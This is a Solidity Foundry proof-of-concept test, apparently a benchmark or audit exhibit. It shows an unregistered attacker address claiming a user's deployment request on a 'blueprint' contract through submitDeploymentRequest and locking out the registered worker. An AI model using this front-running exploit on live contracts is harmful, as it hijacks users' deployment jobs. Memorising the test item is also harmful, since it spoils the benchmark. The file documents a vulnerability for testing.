// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address private constant LEGIT_WORKER = address(0xCAFE);
    address private constant ATTACKER = address(0xBAD);
    address private constant USER = address(0xBEEF);

    string private constant SERVER_URL = "https://example.com";
    string private constant BASE64_PROPOSAL =
        "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _registerLegitimateWorker();

        bytes32 projectId1 = bytes32(uint256(0x1234));
        bytes32 projectId2 = bytes32(uint256(0x5678));

        bytes32 requestId1 = _createDeploymentRequest(projectId1);
        bytes32 requestId2 = _createDeploymentRequest(projectId2);

        bytes memory claim1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectId1, requestId1
        );

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe("legitWorkerSubmitDeploymentRequest", address(blueprint), claim1);
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker should claim fresh request before attack");

        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(projectId2, requestId2);
        assertTrue(claimed, "attacker should be able to claim deployment request");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestId2);
        assertEq(assignedWorker, ATTACKER, "attacker was not assigned as worker");

        bytes memory claim2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectId2, requestId2
        );

        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe("legitWorkerSubmitDeploymentRequest", address(blueprint), claim2);
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker should be blocked after attacker claim");
    }

    function _registerLegitimateWorker() private {
        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"010203");
    }

    function _createDeploymentRequest(bytes32 projectId) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(projectId, BASE64_PROPOSAL, SERVER_URL);
    }
}
